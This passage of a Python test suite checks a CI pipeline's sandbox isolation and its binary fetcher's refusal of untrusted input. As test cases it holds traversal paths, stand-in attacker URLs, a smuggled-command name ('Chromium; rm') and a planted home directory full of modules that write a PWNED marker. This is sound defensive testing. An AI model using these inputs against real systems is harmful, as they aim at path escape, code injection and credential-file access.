                    self.assertNotRegex(line, r"(^|[\s;|&(])sudo ", "%s: bare sudo" % n)
                    self.assertNotRegex(line, r"(^|[\s;|&(])(python3|bash|cat) ", "%s: bare interpreter: %s" % (n, line))
                    for m in re.finditer(r"/usr/bin/python3( -\S+)*", line): self.assertTrue(m.group(0).startswith("/usr/bin/python3 -I -S"), line)
    def test_absolute_commands_in_scripts(self):
        for f in ("ci_run.sh", "ci_sandbox.sh"):
            s = open(os.path.join(CI, f)).read()
            self.assertTrue(s.split("set -", 1)[1].split("\n", 1)[1].startswith("export PATH=/usr/sbin:/usr/bin LC_ALL=C\n"), f)
            code = "\n".join(l for l in s.splitlines() if not l.lstrip().startswith("#"))
            for m in re.finditer(r"python3", code):
                pre = code[max(0, m.start() - 9):m.start()]
                self.assertTrue(pre.endswith("/usr/bin/") or code[m.start() - 1] in "\"'(" or pre.endswith("PY=(/usr/bin/"), "%s: bare python3 near %r" % (f, code[m.start() - 20:m.end() + 10]))
            self.assertNotRegex(code, r"python3 -I (?!-S)", f)
    def test_tools_run_with_I_S(self):
        py = "/usr/bin/python3" if os.path.exists("/usr/bin/python3") else sys.executable
        for t in ("ci_isolation_check.py", "emulator_runner.py", "evidence_collect.py", "evidence_publish.py", "fetch_binaries.py", "cleanup_verify.py",
                  "trusted_path.py", "exec_trust.py", "sandbox_fs.py", "ci_targets.py"):
            code = "import runpy, sys; sys.argv=[%r, '--definitely-not-an-option']\ntry: runpy.run_path(%r, run_name='not_main')\nexcept SystemExit: pass" % (t, os.path.join(CI, t))
            r = subprocess.run([py, "-I", "-S", "-c", code], capture_output=True, text=True, timeout=60)
            self.assertNotIn("ModuleNotFoundError", r.stderr, t); self.assertNotIn("ImportError", r.stderr, t); self.assertEqual(r.returncode, 0, t + r.stderr[-300:])

# ---------------------------------------------------------------- C1.1 R2 / H1 (test-only): online no-untrusted-code invariant
STEP = re.compile(r"^/usr/bin/sudo /usr/bin/bash /usr/lib/darts-ci/ci_run\.sh (online|offline) ([a-z0-9-]+) \d+ (?:--show isolation )?-- "
                  r"/usr/bin/python3 -I -S /usr/lib/darts-ci/([a-z_]+\.py) ?(\S*)")
PACKAGE_CODE = {("emulator_runner.py", "discover"), ("emulator_runner.py", "tests")}           # third-party code executes here
ONLINE_BEFORE = {("ci_isolation_check.py", "--config"), ("emulator_runner.py", "locks"), ("emulator_runner.py", "deps"),
                 ("fetch_binaries.py", "candidates"), ("fetch_binaries.py", "compare"), ("fetch_binaries.py", "install")}
ONLINE_AFTER = {("fetch_binaries.py", "candidates"), ("fetch_binaries.py", "compare")}        # trusted, no subprocess (below)
OFFLINE_AFTER = {("evidence_collect.py", "prepare"), ("evidence_collect.py", "tests")}
def sandbox_steps(n):
    out = []
    for s in steps(n):
        for line in (l.strip() for l in s.get("run", "").splitlines()):
            m = STEP.match(line)
            if m: out.append((m.group(1), m.group(2), m.group(3), m.group(4)))
            elif "ci_run.sh" in line: raise AssertionError("unparsed sandbox step: " + line)
    return out

class OnlineInvariant(unittest.TestCase):
    """H1: verified from the ACTUAL workflow files and runner code, not assumed. Third-party package code executes only in
    offline steps; after the first such step no online step runs anything but the trusted, subprocess-free tool."""
    def test_actual_order_and_allowlists(self):
        seen = {}
        for n in FILES:
            st = sandbox_steps(n); seen[n] = [(m, name, tool, sub) for m, name, tool, sub in st]
            first = next(i for i, (_, _, t, sub) in enumerate(st) if (t, sub) in PACKAGE_CODE)
            for i, (mode, name, tool, sub) in enumerate(st):
                if (tool, sub) in PACKAGE_CODE: self.assertEqual(mode, "offline", "%s: package code online in %s" % (n, name))
                if mode == "online":
                    allowed = ONLINE_BEFORE if i < first else ONLINE_AFTER
                    self.assertIn((tool, sub), allowed, "%s: online step %s runs %s %s %s package code" % (n, name, tool, sub, "before" if i < first else "AFTER"))
                elif i > first and (tool, sub) not in PACKAGE_CODE:
                    self.assertIn((tool, sub), OFFLINE_AFTER, "%s: %s" % (n, name))
        self.assertEqual([x[1] for x in seen["emulator-deps-prepare.yml"]], ["iso-online", "locks", "deps", "discover", "candidates", "compare", "collect"])
        self.assertEqual([x[0] for x in seen["emulator-deps-prepare.yml"]], ["online", "online", "online", "offline", "online", "online", "offline"])
        self.assertEqual([x[1] for x in seen["emulator-tests.yml"]], ["iso-online", "deps", "binaries", "tests", "collect"])
        self.assertEqual([x[0] for x in seen["emulator-tests.yml"]], ["online", "online", "online", "offline", "offline"])
    def test_no_other_step_runs_code_after_the_sandbox(self):
        """Outside ci_run.sh, after the sandbox exists, only the fixed trusted commands run (no npm/pip/node/venv/tool from the home)."""
        ok = (re.compile(r'^/usr/bin/sudo /usr/bin/python3 -I -S /usr/lib/darts-ci/cleanup_verify\.py '), re.compile(r'^/usr/bin/sudo /usr/bin/cat /var/lib/darts-ci/collect\.out > "\$RUNNER_TEMP/bundle\.json"$'),
              re.compile(r'^/usr/bin/python3 -I -S /usr/lib/darts-ci/evidence_publish\.py '))
        for n in FILES:
            st = steps(n); i = next(k for k, s in enumerate(st) if "ci_sandbox.sh" in s.get("run", ""))
            for s in st[i + 1:]:
                for line in (l.strip() for l in s.get("run", "").splitlines() if l.strip()):
                    if STEP.match(line): continue
                    self.assertTrue(any(r.match(line) for r in ok), "%s: unexpected command after sandbox setup: %s" % (n, line))
                self.assertFalse("uses" in s and "checkout" in s["uses"], "no checkout after the sandbox")
    def cmds(self, fn_names):
        tree = ast.parse(open(os.path.join(CI, "emulator_runner.py")).read()); consts = {}
        for node in tree.body:
            if isinstance(node, ast.Assign) and len(node.targets) == 1 and isinstance(node.targets[0], ast.Name) and isinstance(node.value, ast.List):
                consts[node.targets[0].id] = node.value
        found = {}
        for fn in (n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name in fn_names):
            for c in ast.walk(fn):
                if not isinstance(c, ast.Call): continue
                name = ast.unparse(c.func)
                if name in ("quiet", "stream", "subprocess.run", "subprocess.Popen", "tool_major", "os.system", "run_step") or name.startswith(("os.exec", "os.spawn", "os.popen")):
                    a0 = (c.args[1] if len(c.args) > 1 else None) if name == "run_step" else (c.args[0] if c.args else None)
                    if isinstance(a0, ast.Name) and a0.id in consts: a0 = consts[a0.id]
                    found.setdefault(fn.name, []).append(ast.unparse(a0) if a0 is not None else "")
        return found
    def test_online_runner_commands_allowlisted(self):
        """Every command the ONLINE modes (locks, deps) can run, read from the runner's code: npm only with
        --ignore-scripts, pip only wheels (--only-binary; installs also --require-hashes --no-deps), venv, and the
        version probes. No npx, no `npm run`, no node script, no playwright, no shell."""
        found = self.cmds({"mode_locks", "mode_deps", "install_node", "check_toolchain"})
        flat = [c for v in found.values() for c in v]
        self.assertTrue(flat)
        for c in flat:
            if c.startswith("['npm'"): self.assertIn("'--ignore-scripts'", c, c); self.assertNotIn("'run'", c)
            elif "'pip'" in c and "'download'" in c: self.assertIn("'--only-binary=:all:'", c, c)
            elif "'pip'" in c and "'install'" in c:
                for f in ("'--require-hashes'", "'--only-binary=:all:'", "'--no-deps'"): self.assertIn(f, c, c)
            elif c.startswith("[sys.executable, '-m', 'venv'"): pass
            elif c in ("['java', '-version']", "['node', '--version']"): pass
            else: self.fail("online mode runs an unexpected command: " + c)
        for c in flat: self.assertNotRegex(c, r"'(npx|playwright|bash|sh|-c)'", c)
        pkg = self.cmds({"mode_discover", "mode_tests"})
        self.assertTrue(any("playwright" in c for c in pkg.get("mode_discover", [])) and any("npm" in c or "npx" in c for c in pkg.get("mode_tests", [])),
                        "package code is confined to the two offline modes")

FORBIDDEN_MODULES = {"subprocess", "pty", "runpy", "importlib", "ctypes", "pickle", "marshal", "shelve", "multiprocessing", "code", "codeop", "site"}
class PostPackageTools(unittest.TestCase):
    """H1: the only tool that runs ONLINE after package code (fetch_binaries.py candidates/compare) spawns nothing and
    consumes no configuration from the (untrusted) home: proved statically and by running it in a hostile home."""
    def test_static(self):
        src = open(os.path.join(CI, "fetch_binaries.py")).read(); tree = ast.parse(src)
        mods = {a.name.split(".")[0] for n in ast.walk(tree) if isinstance(n, ast.Import) for a in n.names} | \
               {n.module.split(".")[0] for n in ast.walk(tree) if isinstance(n, ast.ImportFrom) and n.module}
        self.assertFalse(mods & FORBIDDEN_MODULES, mods & FORBIDDEN_MODULES)
        self.assertTrue(mods <= set(sys.stdlib_module_names), mods - set(sys.stdlib_module_names))
        for n in ast.walk(tree):
            if isinstance(n, ast.Call):
                f = ast.unparse(n.func)
                self.assertFalse(f.startswith(("os.system", "os.popen", "os.exec", "os.spawn", "os.posix_spawn", "os.fork", "eval", "exec", "__import__", "compile")), f)
        fns = {n.name: n for n in tree.body if isinstance(n, ast.FunctionDef)}
        for name in ("candidates", "compare", "download", "check_url", "check_entry", "check_provenance", "origin_pair", "load_targets", "load_hosts", "https_request"):
            body = ast.unparse(fns[name])
            for bad in ("expanduser", "environ", "getenv", "netrc", "getproxies", "HOME"): self.assertNotIn(bad, body, "%s uses %s" % (name, bad))
        self.assertIn('open(a[3], "x")', src, "outputs are created exclusively (no overwrite, no following a planted link)")
    WRAP = r"""
import sys, os, json
CI, home, argv, blobs = sys.argv[1], sys.argv[2], json.loads(sys.argv[3]), json.loads(sys.argv[4])
ev = []
def hook(name, a):
    if name in ("subprocess.Popen", "os.system", "os.exec", "os.posix_spawn", "os.spawn", "os.fork", "os.forkpty", "pty.spawn", "os.startfile"): ev.append(["exec", name])
    elif name == "open" and isinstance(a[0], (str, bytes)): ev.append(["open", os.path.abspath(os.fsdecode(a[0]))])
sys.addaudithook(hook)
sys.path.insert(0, CI)
import fetch_binaries as FB
class R:
    def __init__(s, b): s.status, s.b = 200, [bytes.fromhex(b)]
    def getheader(s, k): return None
    def read(s, n): return s.b.pop() if s.b else b""
    def close(s): pass
calls = []
def fake(url): calls.append(url); return R(blobs[url])
FB.https_request = fake
rc = FB.main(argv)
mods = sorted({m.__file__ for m in list(sys.modules.values()) if getattr(m, "__file__", None) and os.path.abspath(m.__file__).startswith(home)})
print("@@" + json.dumps({"rc": rc, "ev": ev, "home_modules": mods, "calls": calls, "flags": [sys.flags.isolated, sys.flags.no_site]}))
"""
    def hostile_home(self):
        h = tempfile.mkdtemp(); marker = os.path.join(h, "PWNED")
        evil = "open(%r, 'a').write(__name__ + '\\n')\n" % marker
        for m in ("json.py", "ssl.py", "hashlib.py", "socket.py", "urllib.py", "re.py", "sitecustomize.py", "usercustomize.py", "fetch_binaries.py", "zipfile.py", "tempfile.py"):
            open(os.path.join(h, m), "w").write(evil)
        os.makedirs(os.path.join(h, "http")); open(os.path.join(h, "http", "__init__.py"), "w").write(evil)
        sp = os.path.join(h, ".local", "lib", "python%d.%d" % sys.version_info[:2], "site-packages"); os.makedirs(sp)
        open(os.path.join(sp, "evil.pth"), "w").write("import os; " + evil)
        for cfg in (".netrc", ".npmrc", ".pypirc", ".pythonrc.py", ".config/pip/pip.conf", ".curlrc", ".wgetrc", ".ssl/openssl.cnf", ".gitconfig"):
            p = os.path.join(h, cfg); os.makedirs(os.path.dirname(p), exist_ok=True); open(p, "w").write("planted\n")
        os.makedirs(os.path.join(h, "w", "out"))
        return h, marker
    def run_tool(self, argv, blobs, h):
        w = os.path.join(tempfile.mkdtemp(), "wrap.py"); open(w, "w").write(self.WRAP)
        py = "/usr/bin/python3" if os.path.exists("/usr/bin/python3") else sys.executable
        env = {"HOME": h, "PATH": "/usr/bin:/bin", "LANG": "C.UTF-8"}            # as ci_run.sh: env -i HOME=… PATH=… LANG=…
        r = subprocess.run([py, "-I", "-S", w, CI, h, json.dumps(argv), json.dumps({k: v.hex() for k, v in blobs.items()})],
                           cwd=h, env=env, capture_output=True, text=True, timeout=120)
        line = [l for l in r.stdout.splitlines() if l.startswith("@@")]
        self.assertTrue(line, r.stdout[-500:] + r.stderr[-800:]); return json.loads(line[0][2:])
    def targets(self, h):
        t = os.path.join(h, "w", "targets.json")
        json.dump({"binary_hosts": json.load(open(os.path.join(HERE, "..", "ci-tests", "targets.json")))["binary_hosts"]}, open(t, "w")); return t
    def test_candidates_and_compare_in_hostile_home(self):
        h, marker = self.hostile_home(); t = self.targets(h)
        CDN = "https://cdn.playwright.dev/builds/cft/147.0.7727.15/linux64/chrome-linux64.zip"
        ORG = "https://storage.googleapis.com/chrome-for-testing-public/147.0.7727.15/linux64/chrome-linux64.zip"
        disc = os.path.join(h, "w", "out", "discovered.json"); cand = os.path.join(h, "w", "out", "binaries-candidates.json"); cmp_ = os.path.join(h, "w", "out", "cmp.json")
        json.dump([{"name": "chromium", "kind": "zip", "url": CDN, "dest": ".cache/ms-playwright/chromium-1187", "provenance": {"type": "none", "risk_acceptance": None}}], open(disc, "w"))
        allowed = {disc, cand, t, cmp_}
        for argv, out in ((["candidates", disc, t, cand], cand), (["compare", cand, t, cmp_], cmp_)):
            res = self.run_tool(argv, {CDN: b"zip-bytes", ORG: b"zip-bytes"}, h)
            self.assertEqual(res["rc"], 0, res); self.assertTrue(os.path.exists(out)); self.assertEqual(res["flags"], [1, 1])
            self.assertEqual([e for e in res["ev"] if e[0] == "exec"], [], "no subprocess/exec/fork/spawn")
            in_home = sorted({e[1] for e in res["ev"] if e[0] == "open" and e[1].startswith(h + os.sep)})
            self.assertTrue(set(in_home) <= allowed, "opened home files beyond the step's data: %s" % (set(in_home) - allowed))
            self.assertEqual(res["home_modules"], [], "no module imported from the home or working directory")
        self.assertFalse(os.path.exists(marker), "a planted module, .pth or customize file was executed")
        self.assertEqual(json.load(open(cmp_))[0]["match"], True)

def _disc_entry(**kw):
    e = {"name": "chromium", "kind": "zip", "url": "https://cdn.playwright.dev/builds/chromium/1187/chromium-linux.zip",
         "dest": ".cache/ms-playwright/chromium-1187", "provenance": {"type": "none", "risk_acceptance": None}}
    e.update(kw); return e
class UntrustedDiscovery(unittest.TestCase):
    """H1: discovered.json is written in the sandbox home after package code ran, so it is UNTRUSTED input to the online
    candidates step. Every malformed, traversing or off-allowlist value is refused BEFORE any connection, nothing is
    written, and redirects are validated hop by hop. (Runtime unchanged: these tests document the existing behaviour.)"""
    def setUp(self):
        self.d = tempfile.mkdtemp(); self.t = os.path.join(self.d, "targets.json")
        json.dump({"binary_hosts": json.load(open(os.path.join(HERE, "..", "ci-tests", "targets.json")))["binary_hosts"]}, open(self.t, "w"))
    def run_main(self, disc, op, raw=None):
        ip = os.path.join(self.d, "disc-%d.json" % len(os.listdir(self.d))); out = ip + ".out"
        open(ip, "w").write(raw if raw is not None else json.dumps(disc))
        with mock.patch.object(FB, "https_request", op):
            try: rc, txt = quiet(FB.main, ["candidates", ip, self.t, out])
            except Exception as e: rc, txt = "uncaught " + type(e).__name__, ""
        return rc, os.path.exists(out), txt
    def test_urls_refused_before_contact(self):
        bad = ["http://cdn.playwright.dev/builds/x.zip", "https://cdn.playwright.dev.evil.example/builds/x.zip", "https://evil.example/builds/x.zip",
               "https://cdn.playwright.dev./builds/x.zip", "https://CDN.playwright.dev@evil.example/builds/x.zip", "https://user@cdn.playwright.dev/builds/x.zip",
               "https://cdn.playwright.dev:444/builds/x.zip", "https://cdn.playwright.dev:443@evil.example/builds/x", "https://cdn.playwright.dev/builds/../etc/passwd",
               "https://cdn.playwright.dev/builds/%2e%2e/x", "https://cdn.playwright.dev/builds/%2E%2E/x", "https://cdn.playwright.dev/builds/a%2fb",
               "https://cdn.playwright.dev/builds/a%5Cb", "https://cdn.playwright.dev/builds//x", "https://cdn.playwright.dev/buildsX/x.zip",
               "https://cdn.playwright.dev/builds/x.zip?a=1", "https://cdn.playwright.dev/builds/x.zip#f", "https://cdn.playwright.dev\\@evil/builds/x",
               "https://127.0.0.1/builds/x.zip", "https://[::1]/builds/x.zip", "https://cdn.playwright.dev/builds/x\u00e9.zip", "file:///etc/passwd",
               "https://cdn.playwright.dev/builds/" + "a" * 2100, "", 5, None, ["https://cdn.playwright.dev/builds/x.zip"],
               "https://storage.googleapis.com/other-bucket/x.zip", "https://storage.googleapis.com/chrome-for-testing-publicX/x.zip"]
        for u in bad:
            op = Opener({}); rc, out, txt = self.run_main([_disc_entry(url=u)], op)
            self.assertNotEqual(rc, 0, repr(u)); self.assertFalse(out, repr(u)); self.assertEqual(op.calls, [], "contacted for %r" % (u,))
    def test_redirects_validated_hop_by_hop(self):
        U = _disc_entry()["url"]; ok = "https://cdn.playwright.dev/builds/chromium/1187/b.zip"
        for loc in ("http://cdn.playwright.dev/builds/x.zip", "https://evil.example/builds/x.zip", "https://u@cdn.playwright.dev/builds/x", "//evil.example/builds/x",
                    "/../../etc/passwd", "/builds/%2e%2e/x", "https://cdn.playwright.dev/other/x", "", "x" * 3000):
            op = Opener({}, routes={U: (302, {"Location": loc}, b"")}); rc, out, txt = self.run_main([_disc_entry()], op)
            self.assertNotEqual(rc, 0, loc); self.assertFalse(out); self.assertEqual(op.calls, [U], "redirect target %r must not be contacted" % loc[:60])
        routes = {U: (302, {"Location": ok}, b"")}; routes[ok] = (302, {"Location": U}, b"")
        op = Opener({}, routes=routes); rc, out, _ = self.run_main([_disc_entry()], op)
        self.assertNotEqual(rc, 0); self.assertFalse(out); self.assertLessEqual(len(op.calls), FB.MAX_REDIRECTS + 1, "redirect loop bounded")
        op = Opener({}, routes={U: (404, {}, b"")}); self.assertNotEqual(self.run_main([_disc_entry()], op)[0], 0)
    def test_structure_and_paths(self):
        cases = {"not a list": {"a": 1}, "empty": [], "too many": [_disc_entry()] * 7, "extra key": [_disc_entry(evil=1)],
                 "missing key": [{k: v for k, v in _disc_entry().items() if k != "dest"}], "dest traversal": [_disc_entry(dest=".cache/ms-playwright/../../.ssh")],
                 "dest absolute": [_disc_entry(dest="/etc/cron.d/x")], "dest symlink-style": [_disc_entry(dest=".cache/ms-playwright/x/../../x-1")],
                 "bad name": [_disc_entry(name="Chromium; rm")], "bad kind": [_disc_entry(kind="tar")], "provenance not dict": [_disc_entry(provenance="x")],
                 "provenance unknown type": [_disc_entry(provenance={"type": "trusted"})], "second entry bad": [_disc_entry(), _disc_entry(url="https://evil.example/x")]}
        for why, disc in cases.items():
            op = Opener({_disc_entry()["url"]: b"z"}); rc, out, _ = self.run_main(disc, op)
            self.assertNotEqual(rc, 0, why); self.assertFalse(out, why)
            if why != "second entry bad": self.assertEqual(op.calls, [], why)
        for raw in ("not json", "", "[" * 100000):
            rc, out, _ = self.run_main(None, Opener({}), raw=raw); self.assertNotEqual(rc, 0, raw[:10]); self.assertFalse(out)
        rc, out, _ = self.run_main(["just a string"], Opener({}))
        self.assertNotEqual(rc, 0); self.assertFalse(out)                    # fails closed (see ROBUSTNESS note in the report)
        self.assertEqual(self.run_main(None, Opener({}), raw=json.dumps(["just a string"]))[0], "uncaught AttributeError",
                         "documents current behaviour: a non-object entry raises AttributeError (exit 1 from the CLI, nothing written, nothing contacted)")
    def test_output_never_overwrites_or_follows_a_planted_link(self):
        U = _disc_entry()["url"]; ip = os.path.join(self.d, "d.json"); json.dump([_disc_entry()], open(ip, "w"))
        victim = os.path.join(self.d, "victim"); open(victim, "w").write("keep")
        for planted in ("symlink", "file"):
            out = os.path.join(self.d, "out-" + planted)
            if planted == "symlink": os.symlink(victim, out)
            else: open(out, "w").write("old")
            op = Opener({U: b"z"})
            with mock.patch.object(FB, "https_request", op): rc, _ = quiet(FB.main, ["candidates", ip, self.t, out])
            self.assertEqual(rc, 2, planted); self.assertEqual(open(victim).read(), "keep")
            if planted == "file": self.assertEqual(open(out).read(), "old")
    def test_input_link_is_same_identity_data(self):
        """discovered.json may be a link planted by package code (same uid): it is followed like any input file, which gives
        the tool no access the sandbox user lacks; its content is then validated like any other untrusted content."""
        target = os.path.join(self.d, "elsewhere.json"); json.dump([_disc_entry(url="https://evil.example/x")], open(target, "w"))
        ln = os.path.join(self.d, "link.json"); os.symlink(target, ln); op = Opener({})
        with mock.patch.object(FB, "https_request", op): rc, _ = quiet(FB.main, ["candidates", ln, self.t, ln + ".out"])
        self.assertEqual(rc, 1); self.assertEqual(op.calls, []); self.assertFalse(os.path.exists(ln + ".out"))

class TrustedPathInconclusive(unittest.TestCase):
    def test_classes(self):
        D, F = stat.S_IFDIR | 0o755, stat.S_IFREG | 0o644
        good = {"/": (D, 0, 2), "/usr": (D, 0, 2), "/usr/lib": (D, 0, 2), "/usr/lib/darts-ci": (D, 0, 2), "/usr/lib/darts-ci/a.py": (F, 0, 1)}
        def mk(entries, err=None, walk_err=False):
            def lstat(p):
                if err and p == err: raise PermissionError(13, "denied")
                if p not in entries: raise FileNotFoundError(p)
                m, u, n = entries[p]; return mock.Mock(st_mode=m, st_uid=u, st_nlink=n)
            def walk(root, onerror=None):
                if walk_err: onerror(OSError(13, "x"))
                kids = sorted(p for p in entries if os.path.dirname(p) == root and p != root)
                yield root, [os.path.basename(k) for k in kids if stat.S_ISDIR(entries[k][0])], [os.path.basename(k) for k in kids if not stat.S_ISDIR(entries[k][0])]
            return lstat, walk
        T = "/usr/lib/darts-ci"
        self.assertEqual(TP.check(T, *mk(good)), ([], []))
        f, u = TP.check(T, *mk(good, err="/usr/lib")); self.assertEqual(f, []); self.assertTrue(u, "ancestor not examinable: inconclusive")
        f, u = TP.check(T, *mk(good, err=T + "/a.py")); self.assertTrue(u)
        f, u = TP.check(T, *mk(good, walk_err=True)); self.assertTrue(u, "incomplete enumeration")
        empty = {k: v for k, v in good.items() if k != T + "/a.py"}
        f, u = TP.check(T, *mk(empty)); self.assertTrue(u, "empty tool directory")
        bad = dict(good); bad[T + "/a.py"] = (stat.S_IFREG | 0o666, 0, 1)
        f, u = TP.check(T, *mk(bad, walk_err=True)); self.assertTrue(f and u)
        f, u = TP.ancestors(T, mk(good, err="/usr")[0]); self.assertEqual(f, []); self.assertTrue(u, "--ancestors-only: not examinable = inconclusive")
    def test_exit_codes(self):
        src = open(os.path.join(CI, "trusted_path.py")).read()
        self.assertIn("sys.exit(1 if fail else 2 if unk else 0)", src)
        self.assertIn('"${PY[@]}" "$T/trusted_path.py" "$T" >/dev/null || {', open(os.path.join(CI, "ci_run.sh")).read(), "any non-zero blocks")

class Opener:
    """Fake one-request transport (revision 26): url -> (status, headers, body). Records every contacted URL."""
    def __init__(self, blobs, final=None, routes=None):
        self.blobs, self.calls, self.routes = blobs, [], dict(routes or {})
        self.final = final
    def __call__(self, url):
        self.calls.append(url)
        if url in self.routes: status, headers, body = self.routes[url]
        elif self.final and url in self.blobs and url not in [c for c in self.calls[:-1]]:
            status, headers, body = 302, {"Location": self.final}, b""
        else: status, headers, body = 200, {}, self.blobs[url]
        class R:
            def __init__(s): s.status, s.b = status, io.BytesIO(body)
            def getheader(s, k): return headers.get(k)
            def read(s, n): return s.b.read(n)
            def close(s): pass
        return R()
HOSTS = [{"host": "cdn.playwright.dev", "path_prefix": "/builds/"}, {"host": "storage.googleapis.com", "path_prefix": "/firebase-preview-drop/emulator/"},
         {"host": "storage.googleapis.com", "path_prefix": "/chrome-for-testing-public/"}]
def zipbytes(entries):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for name, data, mode in entries:
            zi = zipfile.ZipInfo(name); zi.external_attr = mode << 16; z.writestr(zi, data)
    return b.getvalue()

class Binaries(unittest.TestCase):
    URL = "https://cdn.playwright.dev/builds/chromium/1187/chromium-linux.zip"
    JAR = "https://storage.googleapis.com/firebase-preview-drop/emulator/firebase-database-emulator-v4.11.2.jar"
    def entries(self, zdata, jdata):
        return [{"name": "chromium", "kind": "zip", "url": self.URL, "dest": ".cache/ms-playwright/chromium-1187", "sha256": hashlib.sha256(zdata).hexdigest(), "size": len(zdata),
                 "provenance": {"type": "none", "risk_acceptance": "issue-10#7523748811"}},
                {"name": "database-emulator", "kind": "file", "url": self.JAR, "dest": ".cache/firebase/emulators/firebase-database-emulator-v4.11.2.jar",
                 "sha256": hashlib.sha256(jdata).hexdigest(), "size": len(jdata),
                 "provenance": {"type": "upstream-package", "package": "firebase-tools@15.37.0", "field": "database.expectedChecksumSHA256"}}]
    def upstream(self, sha, version="15.37.0"):
        d = tempfile.mkdtemp(); p = os.path.join(d, "node_modules", "firebase-tools"); os.makedirs(os.path.join(p, "lib", "emulator"))
        json.dump({"version": version}, open(os.path.join(p, "package.json"), "w"))
        json.dump({"database": {"expectedChecksumSHA256": sha, "remoteUrl": self.JAR, "downloadPathRelativeToCacheDir": "firebase-database-emulator-v4.11.2.jar"}},
                  open(os.path.join(p, "lib", "emulator", "downloadableEmulatorInfo.json"), "w"))
        return d
    def test_urls(self):
        FB.check_url(self.URL, HOSTS)
        for bad in ("http://cdn.playwright.dev/builds/x.zip", "https://evil.example/x.zip", "https://u:p@cdn.playwright.dev/builds/x", "https://cdn.playwright.dev:8443/builds/x",
                    "https://cdn.playwright.dev/builds/x?y=1", "https://storage.googleapis.com/other-bucket/x.jar", "https://storage.googleapis.com/firebase-preview-drop/emulator/../x",
                    "https://cdn.playwright.dev/other/x.zip"):
            with self.assertRaises(FB.Bad, msg=bad): FB.check_url(bad, HOSTS)
    def test_install_verified(self):
        z = zipbytes([("chrome-linux/", b"", stat.S_IFDIR | 0o755), ("chrome-linux/chrome", b"\x7fELF", stat.S_IFREG | 0o755)]); j = b"JAR"
        home = tempfile.mkdtemp(); op = Opener({self.URL: z, self.JAR: j})
        quiet(FB.install, self.entries(z, j), HOSTS, home=home, requester=op, upstream_dir=self.upstream(hashlib.sha256(j).hexdigest()))
        exe = os.path.join(home, ".cache/ms-playwright/chromium-1187/chrome-linux/chrome")
        self.assertTrue(os.access(exe, os.X_OK)); self.assertTrue(os.path.exists(os.path.join(home, ".cache/ms-playwright/chromium-1187", FB.MARKER)))
        self.assertEqual(open(os.path.join(home, ".cache/firebase/emulators/firebase-database-emulator-v4.11.2.jar"), "rb").read(), j)
    def test_no_trust_on_first_use(self):
        z, j = zipbytes([("a", b"x", stat.S_IFREG | 0o644)]), b"J"
        for mut in ({"sha256": None}, {"sha256": "A" * 64}, {"size": None}, {"size": 0}, {"provenance": None},
                    {"provenance": {"type": "none", "risk_acceptance": None}}, {"provenance": {"type": "none", "risk_acceptance": "ok"}},
                    {"provenance": {"type": "signed"}}, {"provenance": {"type": "upstream-package", "package": "evil@1.0.0", "field": "database.x"}}):
            e = self.entries(z, j); e[1].update(mut); op = Opener({self.URL: z, self.JAR: j})
            with self.assertRaises(FB.Bad, msg=str(mut)) as c: FB.install(e, HOSTS, home=tempfile.mkdtemp(), requester=op, upstream_dir=self.upstream(hashlib.sha256(j).hexdigest()))
            self.assertEqual(c.exception.code, 2); self.assertEqual(op.calls, [], "nothing downloaded without every expectation")
        self.assertEqual(quiet(FB.main, ["install", self.targets(None), "--upstream", tempfile.mkdtemp()])[0], 2)
    def test_upstream_provenance(self):
        z, j = zipbytes([("a", b"x", stat.S_IFREG | 0o644)]), b"J"
        for up, code in ((self.upstream("c" * 64), 1), (self.upstream(hashlib.sha256(j).hexdigest(), "15.38.0"), 1), (tempfile.mkdtemp(), 2), (None, 2)):
            op = Opener({self.URL: z, self.JAR: j})
            with self.assertRaises((FB.Bad, OSError)) as c: FB.install(self.entries(z, j), HOSTS, home=tempfile.mkdtemp(), requester=op, upstream_dir=up)
            if isinstance(c.exception, FB.Bad): self.assertEqual(c.exception.code, code)
            self.assertEqual(op.calls, [], "provenance is checked before any download")
    def test_candidates_check_upstream(self):
        j = b"JAR"; op = Opener({self.JAR: j})
        e = {"name": "database-emulator", "kind": "file", "url": self.JAR, "dest": ".cache/firebase/emulators/x.jar", "upstream_sha256": hashlib.sha256(j).hexdigest(),
             "provenance": {"type": "upstream-package", "package": "firebase-tools@15.37.0", "field": "database.expectedChecksumSHA256"}}
        res, _ = quiet(FB.candidates, [e], HOSTS, requester=op); self.assertEqual(res[0]["sha256"], hashlib.sha256(j).hexdigest()); self.assertNotIn("upstream_sha256", res[0])
        with self.assertRaises(FB.Bad): quiet(FB.candidates, [dict(e, upstream_sha256="d" * 64)], HOSTS, requester=Opener({self.JAR: j}))
        c = {"name": "chromium", "kind": "zip", "url": self.URL, "dest": ".cache/ms-playwright/chromium-1", "provenance": {"type": "none", "risk_acceptance": None}}
        res, _ = quiet(FB.candidates, [c], HOSTS, requester=Opener({self.URL: b"z"})); self.assertIsNone(res[0]["provenance"]["risk_acceptance"])
    def targets(self, binaries):
        p = os.path.join(tempfile.mkdtemp(), "t.json"); json.dump({"binary_hosts": HOSTS, "binaries": binaries}, open(p, "w")); return p
    def test_mismatch_installs_nothing(self):
        z, j = zipbytes([("a", b"x", stat.S_IFREG | 0o644)]), b"J"
        home = tempfile.mkdtemp(); op = Opener({self.URL: z + b"tampered", self.JAR: j})
        with self.assertRaises(FB.Bad) as c: quiet(FB.install, self.entries(z, j), HOSTS, home=home, requester=op, upstream_dir=self.upstream(hashlib.sha256(j).hexdigest()))
        self.assertEqual(c.exception.code, 1)
        self.assertFalse(os.path.lexists(os.path.join(home, ".cache/ms-playwright/chromium-1187")))
        self.assertEqual(os.listdir(os.path.join(home, ".cache/ms-playwright")), [], "no staging or partial files left")
    def test_redirect_away(self):
        z, j = zipbytes([("a", b"x", stat.S_IFREG | 0o644)]), b"J"
        op = Opener({self.URL: z, self.JAR: j}, final="http://cdn.playwright.dev/builds/x.zip")
        with self.assertRaises(FB.Bad) as c: FB.install(self.entries(z, j), HOSTS, home=tempfile.mkdtemp(), requester=op,
                                                     upstream_dir=self.upstream(hashlib.sha256(j).hexdigest()))
        self.assertEqual(c.exception.code, 1); self.assertEqual(op.calls, [self.URL], "the downgraded target is never contacted")
    def test_redirects_validated_before_connecting(self):
        CFT = "https://storage.googleapis.com/chrome-for-testing-public/147.0.7727.15/linux64/chrome-linux64.zip"
        MID = "https://cdn.playwright.dev/builds/cft/147.0.7727.15/linux64/chrome-linux64.zip"
